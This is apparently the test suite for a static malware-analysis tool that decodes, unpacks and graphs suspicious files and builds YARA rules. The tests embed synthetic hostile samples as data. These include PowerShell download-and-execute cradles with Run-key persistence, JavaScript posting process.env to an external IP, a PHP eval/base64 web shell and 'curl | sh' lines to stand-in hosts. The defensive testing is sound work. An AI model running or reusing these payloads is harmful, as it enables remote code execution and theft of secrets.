"""Tests for Universal File & Malware Behavioral Flow Analyzer (zero-execution)."""

from __future__ import annotations

import asyncio
import base64
import os
import struct
import tempfile
from pathlib import Path
from unittest.mock import AsyncMock, patch

from fastapi.testclient import TestClient

from backend import app as app_module
from backend.app import app
from backend.engine import ai_scorer
from backend.engine.artifact_analyzer import analyze_artifact_flow


def test_powershell_encoded_command_builds_full_flow():
    inner_ps = (
        "$wc = New-Object Net.WebClient; "
        "$wc.DownloadString('http://198.51.100.77/stage2.ps1') | IEX; "
        "Set-ItemProperty -Path 'HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run' -Name Update -Value 'powershell'"
    )
    b64 = base64.b64encode(inner_ps.encode("utf-16-le")).decode("ascii")
    outer_ps = f"powershell.exe -NoP -W Hidden -EncodedCommand {b64}"

    rec = asyncio.run(analyze_artifact_flow(outer_ps.encode("utf-8"), "loader.ps1"))
    assert rec.ecosystem == "powershell"
    assert rec.risk_score >= 70
    assert any("stage2.ps1" in d.output for d in rec.decoded_layers)
    assert "http://198.51.100.77/stage2.ps1" in rec.embedded_urls
    nids = {n.id for n in rec.flow_graph.nodes}
    assert "art:entry" in nids
    assert any(nid.startswith("art:decode:") for nid in nids)
    assert "art:exec" in nids
    assert "art:persist" in nids
    assert any(nid.startswith("art:net:") for nid in nids)
    assert len(rec.flow_graph.edges) >= 4
    assert "rule witcher_" in rec.yara_draft


def test_javascript_deobfuscation_and_node_exec_flow():
    js_payload = (
        "const { execSync } = require('child_process');\n"
        "const s = String.fromCharCode(104,116,116,112,58,47,47,50,48,51,46,48,46,49,49,51,46,57,57,47,120);\n"
        "const b = Buffer.from('ZXhlY1N5bmMoImN1cmwgaHR0cDovLzIwMy4wLjExMy45OS9wLnNoIik=', 'base64').toString();\n"
        "fetch(s, { method: 'POST', body: JSON.stringify(process.env) });\n"
    )
    rec = asyncio.run(analyze_artifact_flow(js_payload.encode("utf-8"), "helper.js"))
    assert rec.ecosystem == "javascript"
    assert len(rec.decoded_layers) >= 2
    assert any("203.0.113.99" in d.output for d in rec.decoded_layers)
    assert any(c.mitre == "T1059.007" for c in rec.capabilities)
    assert any(c.mitre == "T1552.007" for c in rec.capabilities)


def test_python_ast_call_graph_without_execution():
    # Uses a marker that would raise if code were ever executed
    py_code = (
        "import base64\n"
        "import subprocess\n"
        "def run_stage(cmd):\n"
        "    return subprocess.Popen(cmd, shell=True)\n"
        "def main():\n"
        "    payload = base64.b64decode('aHR0cDovLzE5OC41MS4xMDAuNDUvcC5weQ==')\n"
        "    run_stage(payload)\n"
        "raise RuntimeError('MUST_NOT_EXECUTE')\n"
    )
    rec = asyncio.run(analyze_artifact_flow(py_code.encode("utf-8"), "implant.py"))
    assert rec.ecosystem == "python"
    fn_names = {f.name for f in rec.functions}
    assert "main" in fn_names and "run_stage" in fn_names
    main_fn = next(f for f in rec.functions if f.name == "main")
    assert "run_stage" in main_fn.calls
    assert any(e.label == "CALLS" for e in rec.flow_graph.edges)
    assert "http://198.51.100.45/p.py" in rec.embedded_urls


def test_raw_bin_entropy_xor_recovery_and_embedded_magic():
    xor_key = 0x5A
    hidden = bytes(b ^ xor_key for b in b"http://198.51.100.88/beacon")
    high_ent = bytes((i * 73 + 19) % 256 for i in range(512))
    embedded_zip = b"PK\x03\x04\x14\x00\x00\x00\x00\x00dummyzipdata"
    blob = b"\x00" * 64 + hidden + b"\x00" * 64 + high_ent + embedded_zip

    rec = asyncio.run(analyze_artifact_flow(blob, "firmware.bin"))
    assert rec.ecosystem == "unknown"
    assert len(rec.entropy_profile) > 0
    assert any("198.51.100.88" in x["recovered"] for x in rec.xor_recovered)
    assert any("ZIP" in c.magic_type for c in rec.embedded_carves)
    assert any(n.id.startswith("art:xor:") for n in rec.flow_graph.nodes)
    assert any(n.id.startswith("art:carve:") for n in rec.flow_graph.nodes)


def test_minimal_elf64_inline_syscall_and_so_detection():
    # Minimal valid 64-bit little-endian ELF header + executable .text with mov eax,319; syscall (memfd_create)
    e_ident = b"\x7fELF\x02\x01\x01" + b"\x00" * 9
    ehdr = e_ident + struct.pack("<HHIQQQIHHHHHH", 3, 62, 1, 0x1000, 0, 0, 0, 64, 0, 0, 64, 0, 0)
    # mov eax, 319 (memfd_create); syscall
    text = b"\xb8\x3f\x01\x00\x00\x0f\x05" + b"http://203.0.113.55/drop"
    rec = asyncio.run(analyze_artifact_flow(ehdr + text, "libhook.so"))
    assert rec.ecosystem == "elf"
    assert rec.header_meta.get("is_shared") is True
    assert any(sc["syscall_nr"] == 319 for sc in rec.inline_syscalls)
    assert "http://203.0.113.55/drop" in rec.embedded_urls


def test_ai_explainer_strictly_validates_node_ids():
    mock_reply = (
        '{"what_is_it":"Script Python dropper sintetis.",'
        '"what_it_does":["Decode base64","Jalankan subprocess"],'
        '"summary":"Ringkasan AI terverifikasi.",'
        '"node_notes":['
        '{"id":"art:fn:run_stage","label":"Stage2 Runner","rationale":"Menjalankan payload"},'
        '{"id":"art:fake_hallucinated_node","label":"Fake","rationale":"Should be ignored"}'
        ']}'
    )
    py_code = "import subprocess\ndef run_stage():\n    subprocess.Popen(['id'])\n"
    ai_scorer._get_runtime_config()
    ai_scorer._RUNTIME_CONFIG.update({
        "provider": "openai",
        "base_url": "https://api.openai.com/v1",
        "api_key": "sk-dummy-test-key-1234567890",
        "model": "gpt-4o-mini",
    })
    try:
        with patch("backend.analyzers.artifact_ai._query_llm", new=AsyncMock(return_value=mock_reply)):
            rec = asyncio.run(analyze_artifact_flow(py_code.encode("utf-8"), "drop.py"))
            assert rec.what_is_it == "Script Python dropper sintetis."
            assert rec.ai_mode != "heuristic"
            nids = {n.id: n for n in rec.flow_graph.nodes}
            assert "art:fake_hallucinated_node" not in nids
            assert nids["art:fn:run_stage"].label == "Stage2 Runner"
            assert nids["art:fn:run_stage"].metadata.get("original_name") == "run_stage()"
    finally:
        ai_scorer.reset_runtime_ai_config()


def test_artifact_api_end_to_end_and_report_exports():
    with tempfile.TemporaryDirectory() as tmp:
        os.environ["WITCHER_DB_PATH"] = str(Path(tmp) / "art_test.db")
        app_module.STORE = None
        try:
            with TestClient(app) as client:
                script = "<?php eval(base64_decode('c2hlbGxfZXhlYygiaWQiKTs=')); ?>"
                r = client.post(
                    "/api/artifacts/analyze",
                    files={"file": ("shell.php", script.encode("utf-8"), "application/octet-stream")},
                )
                assert r.status_code == 200, r.text
                data = r.json()
                cid = data["case_id"]
                assert cid.startswith("ART-")
                assert data["ecosystem"] == "php"
                assert any("shell_exec" in d["output"] for d in data["decoded_layers"])

                listing = client.get("/api/artifacts")
                assert listing.status_code == 200
                assert any(a["case_id"] == cid for a in listing.json())

                detail = client.get(f"/api/artifacts/{cid}")
                assert detail.status_code == 200
                assert detail.json()["sha256"] == data["sha256"]

                md = client.post(f"/api/artifacts/{cid}/report?fmt=md")
                assert md.status_code == 200
                assert "Witcher Artifact Flow Report" in md.text

                html_r = client.post(f"/api/artifacts/{cid}/report?fmt=html")
                assert html_r.status_code == 200
                assert "shell.php" in html_r.text

                pdf_r = client.post(f"/api/artifacts/{cid}/report?fmt=pdf")
                assert pdf_r.status_code == 200
                assert pdf_r.content.startswith(b"%PDF")

                exp = client.post(f"/api/artifacts/{cid}/explain-node/art:entry")
                assert exp.status_code == 200

                dele = client.delete(f"/api/artifacts/{cid}")
                assert dele.status_code == 200
                assert client.get(f"/api/artifacts/{cid}").status_code == 404
        finally:
            os.environ.pop("WITCHER_DB_PATH", None)
            app_module.STORE = None


def test_auto_unpack_zlib_payload_merges_stage2_into_dag():
    """Verify zlib-compressed stage-2 script inside a binary is auto-unpacked and merged into the parent DAG flow."""
    import zlib
    stage2 = b"powershell.exe -NoP -W Hidden Invoke-Expression (New-Object Net.WebClient).DownloadString('http://198.51.100.200/evil.ps1')"
    compressed = zlib.compress(stage2)
    blob = b"\x00" * 32 + compressed + b"\x00" * 32

    rec = asyncio.run(analyze_artifact_flow(blob, "dropper.bin"))
    assert len(rec.unpacked_children) >= 1
    assert rec.unpacked_children[0].method.startswith("zlib")
    assert "http://198.51.100.200/evil.ps1" in rec.embedded_urls
    assert rec.risk_score >= 60
    assert any(e.label == "UNPACKED" for e in rec.flow_graph.edges)
    assert any(e.label == "EXEC_STAGE2" for e in rec.flow_graph.edges)
    assert any(n.id.startswith("unp:") for n in rec.flow_graph.nodes)


def test_iterative_rc4_recipe_unpack_updates_dag_and_persists():
    """Verify analyst can run a custom RC4 declarative recipe on a stored artifact and see its DAG dynamically updated."""
    from backend.analyzers.unpack_engine import _rc4_crypt
    inner = b"import subprocess; import urllib.request; urllib.request.urlopen('http://203.0.113.210/c2'); subprocess.Popen(['id'])"
    enc = _rc4_crypt(inner, b"witcherkey")

    with tempfile.TemporaryDirectory() as tmp:
        os.environ["WITCHER_DB_PATH"] = str(Path(tmp) / "rc4_test.db")
        app_module.STORE = None
        try:
            with TestClient(app) as client:
                up = client.post(
                    "/api/artifacts/analyze",
                    files={"file": ("secret_rc4.bin", enc, "application/octet-stream")},
                )
                assert up.status_code == 200
                rec1 = up.json()
                cid = rec1["case_id"]
                assert rec1["has_raw_blob"] is True
                nodes_before = len(rec1["flow_graph"]["nodes"])

                unp = client.post(
                    f"/api/artifacts/{cid}/unpack",
                    json={"recipe": {"strategy": "rc4_utf8", "target": "full", "offset": "0x0", "key": "witcherkey"}},
                )
                assert unp.status_code == 200, unp.text
                rec2 = unp.json()
                assert len(rec2["unpacked_children"]) == 1
                assert len(rec2["flow_graph"]["nodes"]) > nodes_before
                assert "http://203.0.113.210/c2" in rec2["embedded_urls"]

                # Persisted in SQLite
                fetched = client.get(f"/api/artifacts/{cid}").json()
                assert len(fetched["unpacked_children"]) == 1
                assert client.delete(f"/api/artifacts/{cid}").status_code == 200
        finally:
            os.environ.pop("WITCHER_DB_PATH", None)
            app_module.STORE = None


def test_ai_unpack_strategist_rejects_disallowed_strategies_and_applies_valid_xor():
    """AI unpack strategist must reject arbitrary strategies and apply valid allowlisted XOR recipe to expand DAG."""
    inner = b"<?php shell_exec('curl http://198.51.100.123/s.sh | sh'); ?>"
    key = bytes.fromhex("cafe")
    enc = bytes(b ^ key[i % len(key)] for i, b in enumerate(inner))

    mock_ai = (
        '{"recipes":['
        '{"strategy":"exec_python","target":"full","key":"bad","reason":"must be ignored"},'
        '{"strategy":"xor_hex","target":"full","offset":"0x0","key":"cafe","reason":"2-byte XOR crib"}'
        ']}'
    )
    from backend.engine import artifact_analyzer
    from backend.engine.artifact_models import ArtifactFlowRecord

    ai_scorer._get_runtime_config()
    ai_scorer._RUNTIME_CONFIG.update({
        "provider": "openai",
        "base_url": "https://api.openai.com/v1",
        "api_key": "sk-dummy-test-key-1234567890",
        "model": "gpt-4o-mini",
    })
    try:
        with patch("backend.analyzers.artifact_ai._query_llm", new=AsyncMock(return_value=mock_ai)):
            rec = asyncio.run(analyze_artifact_flow(enc, "xored.bin", run_unpack=False))
            rec_updated = asyncio.run(artifact_analyzer.reunpack_artifact_case(rec, enc, recipe=None, use_ai_strategist=True))
            assert isinstance(rec_updated, ArtifactFlowRecord)
            assert not any(a.strategy == "exec_python" for a in rec_updated.unpack_attempts)
            assert len(rec_updated.unpacked_children) >= 1
            assert "http://198.51.100.123/s.sh" in rec_updated.embedded_urls
    finally:
        ai_scorer.reset_runtime_ai_config()


def test_ioc_classifier_anti_false_positive_and_defang():
    from backend.analyzers.ioc_classifier import (
        classify_ip_ioc,
        classify_url,
        defang_indicator,
        group_urls_by_domain,
        is_pseudo_version_ip,
        is_sensitive_path,
        match_known_good_library,
    )

    assert is_pseudo_version_ip("1.47.0.0", has_port=False) is True
    assert is_pseudo_version_ip("1.0.0.0", has_port=False) is True
    assert is_pseudo_version_ip("198.51.100.77", has_port=False) is False
    assert is_pseudo_version_ip("1.47.0.0", has_port=True) is False
    assert classify_ip_ioc("1.47.0.0")["is_noise"] is True

    assert classify_url("http://www.youtube.com/xml/schemas/2015")["is_noise"] is True
    assert classify_url("https://tukaani.org/xz/")["category"] == "docs_oss"
    assert classify_url("https://tukaani.org/xz/")["risk_tier"] == "low"
    assert classify_url("https://discord.gg/abc")["category"] == "social_community"
    assert classify_url("https://github.com/org/repo/releases")["category"] == "repo_release"
    assert classify_url("https://dl-test.workers.dev/pkg.zip")["category"] == "download_cdn"
    assert classify_url("http://198.51.100.77:8080/beacon")["category"] == "c2_suspicious"
    assert classify_url("http://198.51.100.77:8080/beacon")["risk_tier"] == "high"
    assert defang_indicator("https://evil.top/a.ps1") == "hxxps://evil[.]top/a.ps1"

    assert is_sensitive_path("fr_feed.json") is False
    assert is_sensitive_path("config.json") is False
    assert is_sensitive_path("20client.exe") is False
    assert is_sensitive_path("design/fr-client/launcher.json") is False
    assert is_sensitive_path("/etc/shadow") is True
    assert is_sensitive_path(r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run\Updater") is True

    groups = group_urls_by_domain([
        classify_url("https://tukaani.org/"),
        classify_url("https://tukaani.org/xz/"),
        classify_url("https://github.com/user/app"),
    ])
    tukaani = next(g for g in groups if g["domain"] == "tukaani.org")
    assert tukaani["count"] == 2
    assert tukaani["risk_tier"] == "low"

    lib = match_known_good_library("liblzma.dll", ["lzma_alone_decoder", "tukaani.org/xz"])
    assert lib is not None and lib["id"] == "liblzma"


def test_r2_pseudo_function_filter():
    from backend.analyzers.deep_re_engine import _is_real_function

    assert _is_real_function({"name": "section..text", "size": 100}) is False
    assert _is_real_function({"name": "loc.1000", "size": 40}) is False
    assert _is_real_function({"name": "sym.imp.KERNEL32.dll_ExitProcess", "size": 6}) is False
    assert _is_real_function({"name": "lzma_auto_decoder", "size": 0}) is False
    assert _is_real_function({"name": "lzma_auto_decoder", "size": 128}) is True


def test_dotnet_tilde_implmap_pinvoke_parser():
    from backend.analyzers.dotnet_analyzer import _parse_tilde_tables

    str_heap = b"\x00MyMethod\x00kernel32.dll\x00VirtualAllocEx\x00System.Net.Http\x00\x00"
    off_mymethod = 1
    off_k32 = str_heap.index(b"kernel32.dll")
    off_va = str_heap.index(b"VirtualAllocEx")
    off_sys = str_heap.index(b"System.Net.Http")

    valid_mask = (1 << 0x06) | (1 << 0x1A) | (1 << 0x1C) | (1 << 0x23)
    header = struct.pack("<IBBBBQQ", 0, 2, 0, 0, 1, valid_mask, 0)
    counts = struct.pack("<IIII", 1, 1, 1, 1)
    method_row = struct.pack("<IHHHHH", 0x1000, 0, 0, off_mymethod, 0, 1)
    modref_row = struct.pack("<H", off_k32)
    implmap_row = struct.pack("<HHHH", 0, (1 << 1) | 1, off_va, 1)
    asmref_row = struct.pack("<HHHHIHHHH", 4, 0, 0, 0, 0, 0, off_sys, 0, 0)
    assert len(asmref_row) == 20
    tdata = header + counts + method_row + modref_row + implmap_row + asmref_row

    parsed = _parse_tilde_tables(tdata, str_heap)
    assert parsed["parsed"] is True
    assert "System.Net.Http" in parsed["assembly_refs"]
    assert "kernel32.dll" in parsed["module_refs"]
    assert parsed["pinvoke_map"] == [{"dll": "kernel32.dll", "import_name": "VirtualAllocEx", "managed_name": "MyMethod"}]


def test_carved_child_download_defanged_export_and_dynamic_trace():
    import zlib

    # Use a routable public IP (RFC 5737 documentation ranges are intentionally filtered as noise).
    stage2 = b"powershell.exe -NoP -W Hidden Invoke-Expression (New-Object Net.WebClient).DownloadString('http://45.33.32.200/evil.ps1')"
    blob = b"\x00" * 32 + zlib.compress(stage2) + b"\x00" * 32

    with tempfile.TemporaryDirectory() as tmp:
        os.environ["WITCHER_DB_PATH"] = str(Path(tmp) / "enh_test.db")
        app_module.STORE = None
        try:
            with TestClient(app) as client:
                r = client.post(
                    "/api/artifacts/analyze",
                    files={"file": ("dropper.bin", blob, "application/octet-stream")},
                )
                assert r.status_code == 200, r.text
                rec = r.json()
                cid = rec["case_id"]
                assert len(rec["unpacked_children"]) >= 1
                ch = rec["unpacked_children"][0]
                assert ch["has_download"] is True

                dl = client.get(f"/api/artifacts/{cid}/children/{ch['child_id']}/download")
                assert dl.status_code == 200
                assert dl.headers.get("content-type", "").startswith("application/octet-stream")
                assert b"evil.ps1" in dl.content

                csv_exp = client.get(f"/api/artifacts/{cid}/iocs/export?fmt=csv&defang=true")
                assert csv_exp.status_code == 200
                assert "hxxp://45[.]33[.]32[.]200/evil.ps1" in csv_exp.text

                md_exp = client.get(f"/api/artifacts/{cid}/iocs/export?fmt=md&defang=true")
                assert md_exp.status_code == 200
                assert "IOC Export" in md_exp.text

                tr = client.post(
                    f"/api/artifacts/{cid}/dynamic-trace",
                    data={"trace_text": "GET http://45.33.32.200/evil.ps1 dst=45.33.32.200:8080 extra=beacon.evil.xyz"},
                )
                assert tr.status_code == 200
                dyn = tr.json()["dynamic_comparison"]
                assert "45.33.32.200" in dyn["matched_ips"]
                assert "beacon.evil.xyz" in dyn["runtime_only_domains"]

                r2 = client.post(
                    "/api/artifacts/analyze",
                    files={"file": ("dropper_copy.bin", blob, "application/octet-stream")},
                )
                assert r2.status_code == 200
                assert r2.json()["duplicate_of_case_id"] == cid

                assert client.delete(f"/api/artifacts/{cid}").status_code == 200
                assert client.delete(f"/api/artifacts/{r2.json()['case_id']}").status_code == 200
        finally:
            os.environ.pop("WITCHER_DB_PATH", None)
            app_module.STORE = None


def test_flow_builder_skips_fake_invokes_for_symbol_only_functions():
    from backend.analyzers.flow_builder import build_artifact_flow_graph
    from backend.engine.artifact_models import ArtifactFunctionInfo

    fg = build_artifact_flow_graph(
        case_id="ART-TEST",
        filename="launcher.exe",
        sha256="a" * 64,
        created_at="2026-12-27T00:00:00Z",
        ecosystem="dotnet",
        file_kind="PE32+ .NET",
        entry_label=".NET CLR Main",
        entry_offset="0xcc9530",
        packed_suspect=False,
        sections=[],
        exports=[],
        functions=[
            ArtifactFunctionInfo(name="UpdatePlan", display_name="UpdatePlan()", offset="0xcc9530", symbol_only=True),
            ArtifactFunctionInfo(name="InstallSearch", display_name="InstallSearch()", offset="0xcc9530", symbol_only=True),
        ],
        inline_syscalls=[],
        decoded_layers=[],
        xor_hits=[],
        embedded_carves=[],
        capabilities=[],
        embedded_urls=["https://tukaani.org/xz/"],
        embedded_ips=[],
        suspicious_paths=[],
        what_is_it="Launcher",
    )
    assert not any(e.label == "INVOKES" for e in fg.edges)
    assert not any(n.id.startswith("art:fn:") for n in fg.nodes)
    assert all("T1041" not in n.ttp.mitre for n in fg.nodes)


def test_pseudo_readable_deterministic_and_ai_beautify():
    from backend.analyzers.pseudo_readable import rewrite_pseudocode_with_ai, simplify_pseudocode_deterministic

    raw_c = """
undefined4 * __thiscall FUN_004027d0(void *this,undefined4 *param_1)
{
  int *piVar1;
  undefined4 extraout_ECX;
  void *local_10;
  undefined1 *puStack_c;
  undefined4 local_8;
  local_8 = 0xffffffff;
  puStack_c = &LAB_00448b0e;
  local_10 = ExceptionList;
  ExceptionList = &local_10;
  *(undefined ***)this = &PTR_FUN_004529c8;
  __Mtx_init_in_situ((undefined4 *)((int)this + 0x14),2);
  LOCK();
  piVar1 = (int *)(*(int *)(iVar5 + 4) + 4);
  *piVar1 = *piVar1 + 1;
  UNLOCK();
  return this;
}
"""
    res = simplify_pseudocode_deterministic(raw_c, "FUN_004027d0", calls=["FUN_00402750", "__Mtx_init_in_situ"])
    assert "C++ Object / VTable" in res["patterns"]
    assert "Atomic RefCount (shared_ptr)" in res["patterns"]
    assert "std::mutex Init" in res["patterns"]
    assert "extraout_ECX" not in res["readable_code"]
    assert "atomic_increment(piVar1)" in res["readable_code"]
    assert "vtable" in res["readable_code"]
    assert res["suggested_name"].startswith("ctor_")

    # Verify AI rewrite uses mocked LLM cleanly and keeps anti-hallucination mapping
    mock_ai = (
        '{"suggested_name":"init_shared_sync_obj",'
        '"purpose":"Konstruktor objek C++ dengan mutex dan shared_ptr refcount.",'
        '"flow_direction":"Memanggil FUN_00402750 dan menginisialisasi mutex.",'
        '"variable_map":[{"old":"piVar1","new":"ref_count_ptr","meaning":"counter shared_ptr"}],'
        '"readable_code":"obj* init_shared_sync_obj(obj* self, arg* cfg) { self->vtable = &PTR_FUN_004529c8; return self; }",'
        '"confidence":"high"}'
    )
    ai_scorer._get_runtime_config()
    ai_scorer._RUNTIME_CONFIG.update({
        "provider": "openai",
        "base_url": "https://api.openai.com/v1",
        "api_key": "sk-dummy-test-key-1234567890",
        "model": "gpt-4o-mini",
    })
    try:
        with patch("backend.analyzers.pseudo_readable._query_llm", new=AsyncMock(return_value=mock_ai)):
            ai_res = asyncio.run(rewrite_pseudocode_with_ai(raw_c, "FUN_004027d0", offset="0x004027d0", calls=["FUN_00402750"]))
            assert ai_res["suggested_name"] == "init_shared_sync_obj"
            assert ai_res["variable_map"][0]["new"] == "ref_count_ptr"
            assert ai_res["mode"] != "deterministic"
    finally:
        ai_scorer.reset_runtime_ai_config()


def test_string_obf_hunter_vigenere_b64_and_blind_spot():
    import base64
    from types import SimpleNamespace
    from backend.analyzers.string_obf_hunter import detect_network_blind_spot, hunt_obfuscated_strings

    alpha = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789 "
    key = "a1b2c3d4e5f60718293a4b5c6d7e8f90"

    def enc_vigenere_b64(plain: str) -> str:
        b = base64.b64encode(plain.encode("utf-8")).decode("ascii")
        out = []
        for i, ch in enumerate(b):
            idx = alpha.find(ch)
            kidx = alpha.find(key[i % len(key)])
            out.append(alpha[(idx + kidx) % len(alpha)] if idx != -1 and kidx != -1 else ch)
        return "".join(out)

    plains = [
        "198.51.100.42",
        "/gate/index.php",
        "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\RunOnce",
        "shell32.dll",
    ]
    blob = b"\x00" + alpha.encode("ascii") + b"\x00" + key.encode("ascii") + b"\x00"
    for p in plains:
        blob += enc_vigenere_b64(p).encode("ascii") + b"\x00"

    rep = hunt_obfuscated_strings(blob)
    assert rep["decoded_count"] == len(plains)
    assert "vigenere_b64" in rep["method"]
    dec_set = {d["decoded"] for d in rep["decoded_strings"]}
    assert "198.51.100.42" in dec_set
    assert "/gate/index.php" in dec_set

    # Network blind spot triggers when network APIs exist with 0 plaintext IOCs
    fake_imps = [SimpleNamespace(library="WININET.dll", symbol="InternetOpenUrlA", category="network")]
    bs = detect_network_blind_spot(fake_imps, [], [], {"encoded_count": 12, "decoded_count": 0})
    assert bs["active"] is True
    assert bs["severity"] == "high"
    bs_clear = detect_network_blind_spot(fake_imps, ["http://198.51.100.42"], [], {"encoded_count": 12, "decoded_count": 4})
    assert bs_clear["active"] is False


def test_shellcode_hunter_sockaddr_peb_ror13_rwx_stub():
    from backend.analyzers.shellcode_hunter import decode_sockaddr_hex_literal, scan_shellcode_indicators
    from backend.engine.artifact_models import ArtifactSectionInfo

    # Synthetic x64 stub: mov r10, imm64 (AF_INET, port 10000, IP 198.51.100.42) + PEB walk gs:[0x60] + ror r9d, 13
    sa_bytes = struct.pack("<HH", 2, struct.unpack(">H", struct.pack("<H", 10000))[0]) + bytes([198, 51, 100, 42])
    # Wait: port big-endian in sockaddr_in is bytes [0x27, 0x10] = 10000
    sa_bytes = b"\x02\x00" + struct.pack(">H", 10000) + bytes([198, 51, 100, 42])
    stub = b"\x49\xba" + sa_bytes + b"\x65\x48\x8b\x52\x60" + b"\xc1\xc9\x0d" + b"\x90" * 64
    secs = [ArtifactSectionInfo(name=".rmyx", offset=0, size=1024, entropy=4.2, flags=["R", "W", "X"], executable=True, writable=True, suspicious=True)]

    res = scan_shellcode_indicators(stub, sections=secs, import_count=1)
    assert res["peb_walk"] is True
    assert res["ror13_hash"] is True
    assert res["minimal_import_rwx_stub"] is True
    assert any(s["endpoint"] == "198.51.100.42:10000" for s in res["sockaddr_targets"])

    # Also verify Ghidra C literal decoder
    lit = decode_sockaddr_hex_literal("0x2a6433c610270002")
    assert lit is not None and lit["endpoint"] == "198.51.100.42:10000"


def test_quality_yara_builder_filters_noise_and_self_matches():
    from types import SimpleNamespace
    from backend.analyzers.yara_builder import build_quality_yara_rule

    # Build synthetic .NET PE buffer with unique C2 URL + framework noise
    raw = (
        b"MZ"
        + b"\x00" * 64
        + b"https://evil-c2.example/gate/exp40.txt\x00"
        + b"https://docs.rs/rustls/latest\x00"
        + b"https://cloudflare-dns.com/dns-query\x00"
        + b"http://127.0.0.1:8888\x00"
        + b"System.Net.Http\x00WebClient\x00http/1.1H\x00"
    )
    rule = build_quality_yara_rule(
        filename="sample.exe",
        sha256="b" * 64,
        ecosystem="dotnet",
        file_magic="MZ/PE x86 (Windows GUI)",
        strings=["System.Net.Http", "WebClient", "http/1.1H", "kernel32.dll!CreateProcessW"],
        urls=[
            "https://evil-c2.example/gate/exp40.txt",
            "https://docs.rs/rustls/latest",
            "https://cloudflare-dns.com/dns-query",
            "http://127.0.0.1:8888",
        ],
        caps=[SimpleNamespace(indicator="kernel32.dll!CreateProcessW", mitre="T1106")],
        imports=[SimpleNamespace(library="kernel32.dll", symbol="CreateProcessW")],
        raw=raw,
        size_bytes=len(raw),
        risk_score=80,
        verdict="MALICIOUS / HIGH RISK",
    )
    assert "uint16(0) == 0x5A4D" in rule
    assert "filesize <" in rule
    assert "evil-c2.example/gate/exp40.txt" in rule
    assert "docs.rs" not in rule
    assert "cloudflare-dns.com" not in rule
    assert "127.0.0.1:8888" not in rule
    assert "kernel32.dll!CreateProcessW" not in rule
    assert "System.Net.Http" not in rule
    assert "http/1.1H" not in rule
    assert 'quality = "verified_self_match"' in rule


def test_kill_switch_hunter_and_ca_crl_noise_filter():
    from types import SimpleNamespace
    from backend.analyzers.ioc_classifier import classify_url
    from backend.analyzers.kill_switch_hunter import hunt_kill_switches

    # CA/CRL/OCSP/DER cert URLs must be dropped as noise
    assert classify_url("http://crl3.digicert.com/DigiCertAssuredIDCA-1.crl08")["is_noise"] is True
    assert classify_url("http://ocsp.thawte.com0")["is_noise"] is True
    assert classify_url("http://ts-aia.ws.symantec.com/tss-ca-g2.cer0")["is_noise"] is True
    # High-entropy kill-switch canary URL must be high risk
    canary = classify_url("http://www.iuqerfsodp9ifjaposdfjhgosurijfaewrwergwff.com")
    assert canary["is_noise"] is False
    assert canary["risk_tier"] == "high"

    raw = b"http://www.iuqerfsodp9ifjaposdfjhgosurijfaewrwergwff.com\x00Global\\MsWinZonesCacheCounterMutexA\x00"
    imps = [
        SimpleNamespace(library="WININET.dll", symbol="InternetOpenUrlA"),
        SimpleNamespace(library="KERNEL32.dll", symbol="OpenMutexA"),
    ]
    rep = hunt_kill_switches(raw, [], [], imps)
    assert rep["detected"] is True
    kinds = {f["kind"] for f in rep["findings"]}
    assert "network_canary" in kinds
    assert "mutex_guard" in kinds


def test_packer_detector_blind_spot_masquerade_and_yara_fallback():
    from backend.analyzers.packer_detector import detect_packer_and_blind_spots
    from backend.analyzers.shellcode_hunter import scan_shellcode_indicators
    from backend.analyzers.string_obf_hunter import detect_network_blind_spot
    from backend.analyzers.yara_builder import build_quality_yara_rule
    from backend.engine.artifact_models import ArtifactSectionInfo

    secs = [
        ArtifactSectionInfo(name=".text", offset=0, size=0, virtual_size=65536, entropy=0.0, flags=["R", "X"], executable=True),
        ArtifactSectionInfo(name=".rdata", offset=0, size=0, virtual_size=4096, entropy=0.0, flags=["R"]),
        ArtifactSectionInfo(name=".data", offset=0, size=0, virtual_size=16384, entropy=0.0, flags=["R", "W"], writable=True),
        ArtifactSectionInfo(name=".vmp0", offset=0, size=0, virtual_size=131072, entropy=0.0, flags=["R", "X"], executable=True, suspicious=True),
        ArtifactSectionInfo(name=".vmp1", offset=1024, size=600000, virtual_size=600000, entropy=7.92, flags=["R", "X"], executable=True, suspicious=True),
    ]
    fake_raw = b"MZ" + b"\x00" * 1022 + bytes((i * 179 + 37) % 256 for i in range(600000))

    pk = detect_packer_and_blind_spots(
        raw=fake_raw,
        filename="Easy-ANTI-Cheat.exe",
        sections=secs,
        overall_entropy=7.95,
        ecosystem="pe",
        signature_info={"present": False},
        import_count=12,
    )
    assert pk["detected"] is True
    assert pk["protector"] == "VMProtect"
    assert pk["raw_text_wiped"] is True
    assert pk["is_static_blind_spot"] is True
    assert pk["masquerade_hint"] is not None
    assert pk["masquerade_hint"]["mitre"] == "T1036.005"

    # Signed binary must NOT trigger unsigned masquerade hint
    pk_signed = detect_packer_and_blind_spots(
        raw=fake_raw,
        filename="Easy-ANTI-Cheat.exe",
        sections=secs,
        overall_entropy=7.95,
        ecosystem="pe",
        signature_info={"present": True, "signer_cn": "EasyAntiCheat"},
        import_count=12,
    )
    assert pk_signed["masquerade_hint"] is None

    # Blind spot MUST activate for encrypted packer even with 0 imported network APIs
    bs = detect_network_blind_spot([], [], [], {"encoded_count": 0, "decoded_count": 0}, packer_report=pk)
    assert bs["active"] is True
    assert bs["blind_spot_type"] == "encrypted_packer"
    assert bs["protector"] == "VMProtect"

    # High-entropy packed blob >512KB with isolated ROR13 bytes (no PEB walk) must NOT false-flag ror13_hash
    noisy_blob = b"\x00" * 1024 + b"\xc1\xc9\x0d" + b"\xaa" * 600000
    sc = scan_shellcode_indicators(noisy_blob, sections=secs, import_count=12)
    assert sc["peb_walk"] is False
    assert sc["ror13_hash"] is False

    # YARA fallback for packed binary with 0 strings must NOT emit pe.imphash()
    yrule = build_quality_yara_rule(
        filename="Easy-ANTI-Cheat.exe",
        sha256="c" * 64,
        ecosystem="pe",
        file_magic="MZ/PE x86",
        strings=[],
        urls=[],
        caps=[],
        packer_report=pk,
        raw=fake_raw,
        size_bytes=len(fake_raw),
        imphash="45d9a94dc34a9970bbb91822da78d46c",
        risk_score=86,
        verdict="MALICIOUS / HIGH RISK",
    )
    assert "pe.imphash()" not in yrule
    assert 'pe.sections[i].name == ".vmp1"' in yrule
    assert 'packer = "VMProtect"' in yrule
    assert "compile_error" not in yrule

